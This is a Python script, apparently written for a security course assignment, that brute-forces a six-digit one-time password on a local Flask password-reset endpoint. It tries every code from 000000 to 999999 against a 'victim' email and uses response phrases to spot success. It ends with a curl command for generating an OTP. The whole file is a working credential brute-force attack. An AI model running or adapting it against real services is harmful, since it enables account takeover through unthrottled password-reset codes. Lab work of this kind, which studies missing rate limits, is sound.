#!/usr/bin/env python3
# brute_otp.py — SWS304 Assignment 03 OTP Brute-Force

import requests
import time

TARGET_URL   = "http://127.0.0.1:5000/verify-otp"   # endpoint to attack
VICTIM_EMAIL = "victim@example.com"

print("=" * 55)
print("  SWS304 – OTP Brute-Force Attack")
print(f"  Target : {TARGET_URL}")
print(f"  Email  : {VICTIM_EMAIL}")
print(f"  Range  : 000000 – 999999")
print("=" * 55)

start_time = time.time()
found = False

for i in range(1_000_000):          # try every possible 6-digit code
    otp = f"{i:06d}"                # zero-pad so 1 becomes "000001" etc

    try:
        resp = requests.post(
            TARGET_URL,
            data={"email": VICTIM_EMAIL, "otp": otp},
            timeout=5
        )

        # keep updating the same line so the terminal doesn't scroll forever
        print(f"\r[*] Trying OTP: {otp}  |  HTTP {resp.status_code}", end="", flush=True)

        success_phrases = ["password reset allowed", "success", "valid", "allowed", "reset"]

        if resp.status_code == 200 and any(p in resp.text.lower() for p in success_phrases):
            elapsed = time.time() - start_time
            print(f"\n\n[+] SUCCESS! Correct OTP found : {otp}")
            print(f"[+] Server response            : {resp.text.strip()}")
            print(f"[+] Candidates tried           : {i + 1}")
            print(f"[+] Elapsed time               : {elapsed:.2f} seconds")
            found = True
            break

    except requests.ConnectionError:
        print(f"\n[-] Connection refused at OTP {otp}. Is Flask running?")
        break
    except requests.Timeout:
        continue
    except requests.RequestException as e:
        print(f"\n[-] Error at OTP {otp}: {e}")
        continue

if not found:
    print("\n\n[-] OTP not found. Generate a fresh OTP first with:")
    print("    curl -X POST http://127.0.0.1:5000/gen-otp -d 'email=victim@example.com'")